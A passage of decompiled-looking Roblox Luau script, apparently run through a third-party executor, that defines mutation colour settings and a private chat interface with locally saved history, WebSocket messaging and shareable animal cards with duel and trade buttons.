		Color = Color3.fromRGB(0, 153, 181)
	}
}
t1.diamondSettings = {
	Diamond = {
		DisplayText = "Diamond",
		Color = Color3.fromRGB(37, 196, 254),
		RichText = "<font color=\"#25C4FE\">",
		Icon = "rbxassetid://100875709547015",
		Order = 3,
		Modifier = 0.5
	},
	Bloodrot = {
		DisplayText = "Bloodrot",
		Color = Color3.fromRGB(145, 0, 27),
		RichText = "<font color=\"#8A3B3C\">",
		Icon = "rbxassetid://75212036784031",
		Modifier = 1
	},
	Rainbow = {
		DisplayText = "Rainbow",
		Color = Color3.fromRGB(255, 0, 251),
		RichText = "<font color=\"#ff00fb\">",
		Icon = "rbxassetid://83078714090192",
		Order = 4,
		Modifier = 9
	},
	Candy = {
		DisplayText = "Candy",
		Color = Color3.fromRGB(255, 70, 246),
		RichText = "<font color=\"#ff46f6\">",
		Icon = "rbxassetid://84797673698685",
		Order = 5,
		Modifier = 3
	},
	Lava = {
		DisplayText = "Lava",
		Color = Color3.fromRGB(255, 149, 0),
		RichText = "<font color=\"#ff7700\">",
		Icon = "rbxassetid://70800471498231",
		Order = 5,
		Modifier = 5
	},
	Galaxy = {
		DisplayText = "Galaxy",
		Color = Color3.fromRGB(170, 60, 255),
		RichText = "<font color=\"#aa3cff\">",
		Icon = "rbxassetid://139331671405138",
		Order = 6,
		Modifier = 6
	},
	YinYang = {
		DisplayText = "Yin Yang",
		Color = Color3.fromRGB(255, 255, 255),
		RichText = "<font color=\"#ffffff\">",
		Icon = "rbxassetid://112996178302302",
		Order = 7,
		Modifier = 6.5
	},
	Radioactive = {
		DisplayText = "Radioactive",
		Color = Color3.fromRGB(104, 245, 0),
		RichText = "<font color=\"#68f500\">",
		Icon = "rbxassetid://134809510446754",
		Order = 7,
		Modifier = 7.5
	},
	Cursed = {
		DisplayText = "Cursed",
		Color = Color3.fromRGB(245, 56, 56),
		RichText = "<font color=\"#f53838\">",
		Icon = "rbxassetid://139160534192980",
		Order = 8,
		Modifier = 8
	},
	Divine = {
		DisplayText = "Divine",
		Color = Color3.fromRGB(255, 209, 59),
		RichText = "<font color=\"#ffd13b\">",
		Icon = "rbxassetid://117437279650650",
		Order = 9,
		Modifier = 9
	},
	Cyber = {
		DisplayText = "Cyber",
		Color = Color3.fromRGB(121, 219, 255),
		RichText = "<font color=\"#79dbff\">",
		Icon = "rbxassetid://91596580591665",
		Order = 10,
		Modifier = 10
	},
	Phantom = {
		DisplayText = "Phantom",
		Color = Color3.fromRGB(255, 255, 255),
		RichText = "<font color=\"#fff\">",
		Icon = "rbxassetid://133429883380355",
		Order = 11,
		Modifier = 11
	},
	Crystal = {
		DisplayText = "Crystal",
		Color = Color3.fromRGB(195, 137, 229),
		RichText = "<font color=\"#C389E5\">",
		Icon = "rbxassetid://77094906331446",
		Order = 11,
		Modifier = 12
	},
	Eclipse = {
		DisplayText = "Eclipse",
		Color = Color3.fromRGB(255, 219, 111),
		RichText = "<font color=\"#FFDB6F\">",
		Icon = "rbxassetid://76441499433645",
		Order = 12,
		Modifier = 12.5
	}
}
t1.history = {}
t1.unread = {}
t1.entries10 = {}
t1.entries11 = {}
t1.entries12 = {}
t1.entries9 = {}
saveChatHistory = function()
	if not writefile then
		return
	end

	pcall(function()
		writefile("ZLChat_History.txt", HttpService:JSONEncode({
			history = t1.history,
			unread = t1.unread
		}))
	end)
end

do
	t1.loadChatHistory = function()
		if not readfile then
			return
		end

		pcall(function()
			if isfile("ZLChat_History.txt") then
				local data = HttpService:JSONDecode(readfile("ZLChat_History.txt"))

				if data then
					t1.history = data.history or {}
					t1.unread = data.unread or {}

					local v338 = os.time() - 604800

					for k, v in pairs(t1.history) do
						local t17 = {}

						for _, v2 in ipairs(v) do
							if v338 < v2.timestamp then
								table.insert(t17, v2)
							end
						end

						if #t17 > 0 then
							t1.history[k] = t17
						else
							t1.history[k] = nil
						end
					end

					saveChatHistory()
				end
			end
		end)
	end
end

t1.loadChatHistory()

do
	t1.appendChatMessage = function(p70, p71, p72, p73, p74, p75)
		if not t1.history[p70] then
			t1.history[p70] = {}
		end

		local t18 = {
			sender = p71,
			text = p72 or "",
			isOwn = p73,
			isCard = p74 or false,
			animalData = p75,
			timestamp = os.time()
		}

		t18.id = tostring(os.time()) .. "_" .. tostring(math.random(1000, 9999))
		t18.targetUserId = p70
		t18.senderUserId = p73 and LocalPlayer.UserId or nil
		table.insert(t1.history[p70], t18)

		if #t1.history[p70] > 100 then
			table.remove(t1.history[p70], 1)
		end

		saveChatHistory()

		if not (p73 or t1.entries11[p70]) then
			t1.unread[p70] = (t1.unread[p70] or 0) + 1
			t1.entries10[p70] = true
			saveChatHistory()
			updateChatNotificationsUI()
		end
	end
end

do
	t1.markConversationRead = function(p76)
		if t1.unread[p76] then
			t1.unread[p76] = nil
			t1.entries10[p76] = nil
			saveChatHistory()
			updateChatNotificationsUI()
		end
	end
end

do
	t1.getConversationMessages = function(p77)
		return t1.history[p77] or {}
	end
end

do
	t1.getConversationSummaries = function()
		local t19 = {}

		for k, v in pairs(t1.history) do
			if #v > 0 then
				local v348 = v[#v]
				local v349 = t1.unread[k] or 0
				local s4 = "Unknown"
				local v351, v352, v353 = ipairs(v)
				local v354 = v10(v351, v352, v353)

				while true do
					local v355 = table.pack(v354())

					if v355[1] then
						local v356 = v355[3]

						if not v356.isOwn then
							s4 = v356.sender

							break
						end
					else
						break
					end
				end

				if s4 == "Unknown" or s4 == LocalPlayer.Name then
					local v357, v358, v359 = ipairs(v)
					local v360 = v10(v357, v358, v359)

					while true do
						local v361 = table.pack(v360())

						if v361[1] then
							local v362 = v361[3]

							if v362.isOwn and v362.targetUserId then
								s4 = "Usuario " .. tostring(v362.targetUserId):sub(1, 4)

								break
							end
						else
							break
						end
					end
				end

				if s4 == "Unknown" or s4 == LocalPlayer.Name then
					s4 = v348.sender
				end

				table.insert(t19, {
					userId = k,
					username = s4,
					lastMessage = v348,
					unreadCount = v349,
					timestamp = v348.timestamp
				})
			end
		end

		table.sort(t19, function(p78, p79)
			return p78.timestamp > p79.timestamp
		end)

		return t19
	end
end

updateChatNotificationsUI = function()
	local n6 = 0

	for _, v in pairs(t1.unread) do
		n6 += v
	end

	for _, v in ipairs(t1.entries12) do
		if v and v.Parent then
			if n6 > 0 then
				local text

				if n6 > 9 then
					text = "💬" .. " " .. n6
				else
					text = "💬" .. " " .. n6
				end

				v.Text = text
				v.TextColor3 = Color3.fromRGB(0, 190, 255)
			else
				v.Text = "💬"
				v.TextColor3 = Color3.fromRGB(100, 200, 255)
			end
		end
	end
end
t1.createFrame = function(p80, p81)
	if not p80 or not p80.animal then
		return nil
	end

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, -10, 0, 85)
	Frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
	Frame.BackgroundTransparency = 0.3
	Frame.BorderSizePixel = 1
	Frame.BorderColor3 = Color3.fromRGB(60, 60, 60)
	Frame.ZIndex = 7000
	Frame.Parent = p81

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 6)
	UICorner.Parent = Frame

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.FillDirection = Enum.FillDirection.Horizontal
	UIListLayout.Padding = UDim.new(0, 6)
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
	UIListLayout.Parent = Frame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 4)
	UIPadding.PaddingBottom = UDim.new(0, 4)
	UIPadding.PaddingLeft = UDim.new(0, 4)
	UIPadding.PaddingRight = UDim.new(0, 4)
	UIPadding.Parent = Frame

	local Frame2 = Instance.new("Frame")

	Frame2.Size = UDim2.new(0, 55, 1, 0)
	Frame2.BackgroundTransparency = 1
	Frame2.LayoutOrder = 1
	Frame2.Parent = Frame

	local ViewportFrame = Instance.new("ViewportFrame")

	ViewportFrame.Size = UDim2.new(1, 0, 1, 0)
	ViewportFrame.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	ViewportFrame.BorderSizePixel = 1
	ViewportFrame.BorderColor3 = Color3.fromRGB(80, 80, 80)
	ViewportFrame.ZIndex = 7001
	ViewportFrame.Parent = Frame2

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 4)
	UICorner2.Parent = ViewportFrame

	local Camera = Instance.new("Camera")

	Camera.FieldOfView = 45
	ViewportFrame.CurrentCamera = Camera
	Camera.Parent = ViewportFrame

	local WorldModel = Instance.new("WorldModel")

	WorldModel.Parent = ViewportFrame
	task.spawn(function()
		local animal = p80.animal or ""
		local v379 = t1.BrainrotAssets.getModel(animal)

		if v379 then
			local clone = v379:Clone()
			local mutation = p80.mutation or "None"

			if mutation ~= "None" then
				applyMutationEffects(clone, mutation, animal)
			end

			if not clone.PrimaryPart then
				local RootPart = clone:FindFirstChild("RootPart", true)

				if RootPart and RootPart:IsA("BasePart") then
					clone.PrimaryPart = RootPart
				end
			end

			if clone.PrimaryPart then
				clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(160), 0))

				local _, v384 = clone:GetBoundingBox()

				Camera.CFrame = CFrame.new(Vector3.new(0, v384.Y / 2, math.max(v384.X, v384.Y, v384.Z) * 1.6), Vector3.new(0, v384.Y / 2, 0))
			end

			clone.Parent = WorldModel
		end
	end)

	local Frame3 = Instance.new("Frame")

	Frame3.Size = UDim2.new(0.45, 0, 1, 0)
	Frame3.BackgroundTransparency = 1
	Frame3.LayoutOrder = 2
	Frame3.ZIndex = 9000
	Frame3.Parent = Frame

	local UIListLayout2 = Instance.new("UIListLayout")

	UIListLayout2.Padding = UDim.new(0, 1)
	UIListLayout2.HorizontalAlignment = Enum.HorizontalAlignment.Left
	UIListLayout2.VerticalAlignment = Enum.VerticalAlignment.Center
	UIListLayout2.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout2.Parent = Frame3

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 18)
	TextLabel.BackgroundTransparency = 1
	TextLabel.Text = p80.displayName or p80.animal or "Unknown"
	TextLabel.TextColor3 = Color3.fromRGB(0, 220, 255)
	TextLabel.TextSize = 11
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel.TextTruncate = Enum.TextTruncate.AtEnd
	TextLabel.LayoutOrder = 1
	TextLabel.ZIndex = 9000
	TextLabel.Parent = Frame3

	local TextLabel2 = Instance.new("TextLabel")

	TextLabel2.Size = UDim2.new(1, 0, 0, 16)
	TextLabel2.BackgroundTransparency = 1
	TextLabel2.Text = "⭐ " .. (p80.rarity or "Unknown")
	TextLabel2.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextLabel2.TextSize = 9
	TextLabel2.Font = Enum.Font.Gotham
	TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel2.LayoutOrder = 2
	TextLabel2.ZIndex = 9000
	TextLabel2.Parent = Frame3

	local TextLabel3 = Instance.new("TextLabel")

	TextLabel3.Size = UDim2.new(1, 0, 0, 16)
	TextLabel3.BackgroundTransparency = 1
	TextLabel3.Text = "💰 " .. (p80.genText or "$0/s")
	TextLabel3.TextColor3 = Color3.fromRGB(255, 200, 100)
	TextLabel3.TextSize = 9
	TextLabel3.Font = Enum.Font.Gotham
	TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel3.LayoutOrder = 3
	TextLabel3.Parent = Frame3
	TextLabel3.ZIndex = 9000

	local TextLabel4 = Instance.new("TextLabel")

	TextLabel4.Size = UDim2.new(1, 0, 0, 16)
	TextLabel4.BackgroundTransparency = 1
	TextLabel4.ZIndex = 9000

	local mutation = p80.mutation or "None"

	if mutation ~= "None" and t1.diamondSettings[mutation] then
		TextLabel4.RichText = true
		TextLabel4.Text = string.format("✨ <font color=\"#%s\">%s</font>", t1.diamondSettings[mutation].Color:ToHex(), mutation)
	else
		TextLabel4.Text = "✨ No mutation"
		TextLabel4.TextColor3 = Color3.fromRGB(150, 150, 150)
	end

	TextLabel4.TextSize = 9
	TextLabel4.Font = Enum.Font.Gotham
	TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
	TextLabel4.LayoutOrder = 4
	TextLabel4.Parent = Frame3

	local Frame4 = Instance.new("Frame")

	Frame4.Size = UDim2.new(0, 70, 1, 0)
	Frame4.BackgroundTransparency = 1
	Frame4.LayoutOrder = 3
	Frame4.Parent = Frame

	local UIListLayout3 = Instance.new("UIListLayout")

	UIListLayout3.FillDirection = Enum.FillDirection.Vertical
	UIListLayout3.Padding = UDim.new(0, 4)
	UIListLayout3.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout3.VerticalAlignment = Enum.VerticalAlignment.Center
	UIListLayout3.Parent = Frame4

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0.9, 0, 0.35, 0)
	TextButton.Text = "⚔️"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.Font = Enum.Font.GothamBold
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 7002
	TextButton.Parent = Frame4

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 4)
	UICorner3.Parent = TextButton

	local TextLabel5 = Instance.new("TextLabel")

	TextLabel5.Size = UDim2.new(0, 60, 0, 18)
	TextLabel5.Position = UDim2.new(0.5, -30, 1, 4)
	TextLabel5.Text = "Duel"
	TextLabel5.TextSize = 9
	TextLabel5.TextColor3 = Color3.new(1, 1, 1)
	TextLabel5.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	TextLabel5.BackgroundTransparency = 0.3
	TextLabel5.BorderSizePixel = 0
	TextLabel5.Visible = false
	TextLabel5.ZIndex = 7003
	TextLabel5.Parent = TextButton

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 3)
	UICorner4.Parent = TextLabel5
	TextButton.MouseEnter:Connect(function()
		TextLabel5.Visible = true
	end)
	TextButton.MouseLeave:Connect(function()
		TextLabel5.Visible = false
	end)

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.9, 0, 0.35, 0)
	TextButton2.Text = "📦"
	TextButton2.TextColor3 = Color3.new(1, 1, 1)
	TextButton2.TextSize = 12
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(0, 150, 255)
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 7002
	TextButton2.Parent = Frame4

	local UICorner5 = Instance.new("UICorner")

	UICorner5.CornerRadius = UDim.new(0, 4)
	UICorner5.Parent = TextButton2

	local TextLabel6 = Instance.new("TextLabel")

	TextLabel6.Size = UDim2.new(0, 60, 0, 18)
	TextLabel6.Position = UDim2.new(0.5, -30, 1, 4)
	TextLabel6.Text = "Trade"
	TextLabel6.TextSize = 9
	TextLabel6.TextColor3 = Color3.new(1, 1, 1)
	TextLabel6.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	TextLabel6.BackgroundTransparency = 0.3
	TextLabel6.BorderSizePixel = 0
	TextLabel6.Visible = false
	TextLabel6.ZIndex = 7003
	TextLabel6.Parent = TextButton2

	local UICorner6 = Instance.new("UICorner")

	UICorner6.CornerRadius = UDim.new(0, 3)
	UICorner6.Parent = TextLabel6
	TextButton2.MouseEnter:Connect(function()
		TextLabel6.Visible = true
	end)
	TextButton2.MouseLeave:Connect(function()
		TextLabel6.Visible = false
	end)

	local userId = p80.userId
	local username = p80.username

	TextButton.MouseButton1Click:Connect(function()
		if userId and username then
			local v404 = t1.entries9[userId]

			if v404 then
				v404:Destroy()
				t1.entries9[userId] = nil
			end

			showInvitePopup(username, userId, false)
		end
	end)
	TextButton2.MouseButton1Click:Connect(function()
		if userId and username then
			local v405 = t1.entries9[userId]

			if v405 then
				v405:Destroy()
				t1.entries9[userId] = nil
			end

			showInvitePopup(username, userId, true)
		end
	end)

	return Frame
end
openPrivateChat = function(p82, p83, p84, p85)
	if t1.entries9[p83] then
		t1.entries9[p83]:Destroy()
		t1.entries9[p83] = nil

		return
	end

	t1.markConversationRead(p83)

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(0, 280, 0, 320)
	Frame.Position = UDim2.new(0.5, -140, 0.5, -160)
	Frame.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	Frame.BackgroundTransparency = 0.15
	Frame.BorderSizePixel = 0
	Frame.ZIndex = 6000
	Frame.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = Frame

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 35)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.Text = "💬 " .. p82
	TextLabel.TextColor3 = p84 and Color3.fromRGB(100, 200, 255) or Color3.fromRGB(0, 220, 255)
	TextLabel.TextSize = 14
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 6001
	TextLabel.Parent = Frame

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 25, 0, 25)
	TextButton.Position = UDim2.new(1, -30, 0, 5)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 6002
	TextButton.Parent = Frame

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		Frame:Destroy()
		t1.entries9[p83] = nil
		t1.entries11[p83] = nil
	end)

	local Frame2 = Instance.new("Frame")

	Frame2.Size = UDim2.new(1, -10, 0, 30)
	Frame2.Position = UDim2.new(0, 5, 0, 40)
	Frame2.BackgroundTransparency = 1
	Frame2.ZIndex = 6000
	Frame2.Parent = Frame

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton2.Position = UDim2.new(0, 0, 0, 0)
	TextButton2.Text = "🎴 Send"
	TextButton2.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextButton2.TextSize = 11
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton2.BackgroundTransparency = 0.3
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 6000
	TextButton2.Parent = Frame2

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 5)
	UICorner4.Parent = TextButton2

	local TextButton3 = Instance.new("TextButton")

	TextButton3.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton3.Position = UDim2.new(0.55, 0, 0, 0)
	TextButton3.Text = "🗑️ Limpiar"
	TextButton3.TextColor3 = Color3.fromRGB(255, 100, 100)
	TextButton3.TextSize = 11
	TextButton3.Font = Enum.Font.GothamBold
	TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton3.BackgroundTransparency = 0.3
	TextButton3.BorderSizePixel = 0
	TextButton3.ZIndex = 6000
	TextButton3.Parent = Frame2

	local UICorner5 = Instance.new("UICorner")

	UICorner5.CornerRadius = UDim.new(0, 5)
	UICorner5.Parent = TextButton3

	local function v417(p86)
		p86.MouseEnter:Connect(function()
			TweenService:Create(p86, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.1
			}):Play()
		end)
		p86.MouseLeave:Connect(function()
			TweenService:Create(p86, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.3
			}):Play()
		end)
	end

	v417(TextButton2)
	v417(TextButton3)

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Name = "PrivateMessages"
	ScrollingFrame.Size = UDim2.new(1, -10, 1, -80)
	ScrollingFrame.Position = UDim2.new(0, 5, 0, 75)
	ScrollingFrame.BackgroundTransparency = 1
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 3
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	ScrollingFrame.ZIndex = 6002
	ScrollingFrame.Parent = Frame

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Padding = UDim.new(0, 4)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.PaddingTop = UDim.new(0, 5)
	UIPadding.PaddingLeft = UDim.new(0, 2)
	UIPadding.PaddingRight = UDim.new(0, 2)
	UIPadding.Parent = ScrollingFrame

	local TextBox = Instance.new("TextBox")

	TextBox.Size = UDim2.new(1, -65, 0, 30)
	TextBox.Position = UDim2.new(0, 5, 1, -35)
	TextBox.PlaceholderText = "Escribe..."
	TextBox.Text = ""
	TextBox.TextSize = 12
	TextBox.TextColor3 = Color3.new(1, 1, 1)
	TextBox.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextBox.BorderSizePixel = 0
	TextBox.ClearTextOnFocus = false
	TextBox.ZIndex = 9999
	TextBox.Parent = Frame

	local TextButton4 = Instance.new("TextButton")

	TextButton4.Size = UDim2.new(0, 55, 0, 30)
	TextButton4.Position = UDim2.new(1, -60, 1, -35)
	TextButton4.Text = "Send"
	TextButton4.TextSize = 12
	TextButton4.TextColor3 = Color3.new(1, 1, 1)
	TextButton4.BackgroundColor3 = Color3.fromRGB(40, 167, 69)
	TextButton4.BorderSizePixel = 0
	TextButton4.ZIndex = 9999
	TextButton4.Parent = Frame

	local UICorner6 = Instance.new("UICorner")

	UICorner6.CornerRadius = UDim.new(0, 5)
	UICorner6.Parent = TextButton4
	t1.entries9[p83] = Frame
	t1.entries11[p83] = Frame

	local v424 = "private_" .. tostring(math.min(LocalPlayer.UserId, p83)) .. "_" .. tostring(math.max(LocalPlayer.UserId, p83))

	local function v425(p87, p88, p89, p90, p91)
		local Frame3 = Instance.new("Frame")

		Frame3.Size = UDim2.new(1, -10, 0, 0)
		Frame3.BackgroundTransparency = 1
		Frame3.AutomaticSize = Enum.AutomaticSize.Y
		Frame3.Parent = ScrollingFrame
		Frame3.ZIndex = 7000

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, 0, 0, 0)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.TextWrapped = true
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel2.TextYAlignment = Enum.TextYAlignment.Top
		TextLabel2.TextColor3 = p89 and Color3.fromRGB(100, 200, 255) or Color3.fromRGB(0, 220, 255)
		TextLabel2.TextSize = 11
		TextLabel2.RichText = true
		TextLabel2.ZIndex = 7003
		TextLabel2.AutomaticSize = Enum.AutomaticSize.Y
		TextLabel2.Parent = Frame3

		local v428 = p89 and "100,200,255" or "255,215,0"

		if p90 then
			if not p91 then
				TextLabel2.Text = string.format("<font color=\"rgb(%s)\"><b>%s:</b></font> %s", v428, p87, p88)
				task.wait(0.05)
				ScrollingFrame.CanvasPosition = Vector2.new(0, ScrollingFrame.CanvasSize.Y.Offset)

				return
			end

			local Frame4 = Instance.new("Frame")

			Frame4.Size = UDim2.new(1, 0, 0, 0)
			Frame4.BackgroundTransparency = 1
			Frame4.AutomaticSize = Enum.AutomaticSize.Y
			Frame4.Parent = Frame3
			t1.createFrame(p91, Frame4)
		else
			TextLabel2.Text = string.format("<font color=\"rgb(%s)\"><b>%s:</b></font> %s", v428, p87, p88)
		end

		task.wait(0.05)
		ScrollingFrame.CanvasPosition = Vector2.new(0, ScrollingFrame.CanvasSize.Y.Offset)
	end

	local v430 = t1.getConversationMessages(p83)

	for _, v in ipairs(v430) do
		if v.isCard then
			v425(v.sender, "", v.isOwn, true, v.animalData)
		else
			v425(v.sender, v.text, v.isOwn)
		end
	end

	local function v433(p92)
		if p92 ~= "" then
			if not (#p92 > 200) then
				v425(LocalPlayer.Name, p92, true)
				t1.appendChatMessage(p83, LocalPlayer.Name, p92, true, false, nil)
				TextBox.Text = ""

				if t1.socketConnection then
					if t1.isSocketConnected then
						local Send = t1.socketConnection.Send or t1.socketConnection.send

						if Send then
							local json = HttpService:JSONEncode({
								type = "private_message",
								room = v424,
								fromUserId = LocalPlayer.UserId,
								fromUsername = LocalPlayer.Name,
								toUserId = p83,
								toUsername = p82,
								text = p92,
								isCard = false,
								timestamp = os.time()
							})

							pcall(function()
								Send(t1.socketConnection, json)
							end)
						end
					end
				end

				return
			end
		end
	end
	local function v436(p93)
		if not p93 then
			print("❌ animalData es nil")

			return
		end

		if not t1.socketConnection then
			print("❌ wsConnection es nil")
			showNotification("❌ Error", "No WebSocket connection", 3, true)

			return
		end

		if not t1.isSocketConnected then
			print("❌ wsConnected es false")
			showNotification("❌ Error", "WebSocket not connected", 3, true)

			return
		end

		if not t1.isSocketAuthenticated then
			print("❌ wsAuthenticated es false")
			showNotification("❌ Error", "No autenticado con el servidor", 3, true)

			return
		end

		v425(LocalPlayer.Name, "", true, true, p93)
		t1.appendChatMessage(p83, LocalPlayer.Name, "", true, true, p93)

		local Send = t1.socketConnection.Send or t1.socketConnection.send

		if not Send then
			print("❌ WebSocket has no Send/send method")
			showNotification("❌ Error", "WebSocket does not support sending", 3, true)

			return
		end

		local json = HttpService:JSONEncode({
			type = "private_message",
			room = v424,
			fromUserId = LocalPlayer.UserId,
			fromUsername = LocalPlayer.Name,
			toUserId = p83,
			toUsername = p82,
			text = "",
			isCard = true,
			animalData = {
				animal = p93.animal,
				displayName = p93.displayName,
				rarity = p93.rarity,
				genText = p93.genText,
				mutation = p93.mutation or "None",
				traits = p93.traits or "None",
				userId = LocalPlayer.UserId,
				username = LocalPlayer.Name
			},
			timestamp = os.time()
		})
		local ok, result = pcall(function()
			Send(t1.socketConnection, json)
		end)

		if ok then
			print("✅ Mensaje enviado exitosamente")
			showNotification("✅ Enviado", "Tarjeta enviada a " .. p82, 2)
		else
			print("❌ Error sending:", result)
			showNotification("❌ Error", "Failed to send: " .. tostring(result), 3, true)
		end
	end

	registerChatCallback(Frame, v436)
	TextButton2.MouseButton1Click:Connect(function()
		local v441 = p83
		local v442 = p82

		if Frame and Frame.Parent then
			Frame.Visible = false
		end

		showAnimalSelectionMenuForChat(v441, v442)
	end)
	TextButton3.MouseButton1Click:Connect(function()
		for _, child in ipairs(ScrollingFrame:GetChildren()) do
			if child:IsA("Frame") and child.Name ~= "MainLayout" and child.Name ~= "FramePadding" then
				child:Destroy()
			end
		end

		v425("Sistema", "🧹 Chat limpiado", false)
	end)

	local connection

	if t1.socketConnection and t1.socketConnection.OnMessage then
		connection = t1.socketConnection.OnMessage:Connect(function(p94)
			local v446 = p94:gsub("[%z\1-\31]", "")
			local ok, result = pcall(function()
				return HttpService:JSONDecode(v446)
			end)

			if ok and result and result.type == "private_message" and result.room == v424 and Frame and Frame.Parent then
				local v449 = result.fromUserId == LocalPlayer.UserId

				if v449 then
					print("📨 Mensaje propio recibido (ignorado para evitar duplicado)")

					return
				end

				t1.markConversationRead(p83)

				if result.isCard and result.animalData then
					v425(result.fromUsername, "", v449, true, result.animalData)
					t1.appendChatMessage(p83, result.fromUsername, "", v449, true, result.animalData)
				else
					v425(result.fromUsername, result.text, v449)
					t1.appendChatMessage(p83, result.fromUsername, result.text, v449)
				end
			end
		end)
	end

	TextButton4.MouseButton1Click:Connect(function()
		v433(TextBox.Text)
	end)
	TextBox.FocusLost:Connect(function(enterPressed)
		if enterPressed then
			v433(TextBox.Text)
		end
	end)

	local u450 = false
	local Position
	local Position2

	TextLabel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u450 = true
			Position = input.Position
			Position2 = Frame.Position

			local connection2 = UserInputService.InputChanged:Connect(function(input2)
				if u450 then
					if input2.UserInputType == Enum.UserInputType.MouseMovement then
						local v454 = input2.Position - Position

						Frame.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v454.X, Position2.Y.Scale, Position2.Y.Offset + v454.Y)
					end
				end
			end)
			local connection3

			connection3 = UserInputService.InputEnded:Connect(function(input2)
				if input2.UserInputType == Enum.UserInputType.MouseButton1 then
					u450 = false
					connection2:Disconnect()
					connection3:Disconnect()
				end
			end)
		end
	end)
	Frame.Destroying:Connect(function()
		t1.entries9[p83] = nil
		t1.entries11[p83] = nil

		if connection then
			connection:Disconnect()
		end

		updateChatNotificationsUI()
	end)

	if #v430 == 0 then
		v425("Sistema", "💬 Chat privado con " .. p82, false)
	end

	if p85 then
		task.wait(0.3)
		v436(p85)
	end
end
showAnimalShareMenu = function(p95, p96, p97)
	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, 0, 1, 0)
	Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	Frame.BackgroundTransparency = 0.4
	Frame.ZIndex = 8000
	Frame.Parent = t1.zlChat

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(1, 0, 1, 0)
	TextButton.BackgroundTransparency = 1
	TextButton.Text = ""
	TextButton.ZIndex = 8000
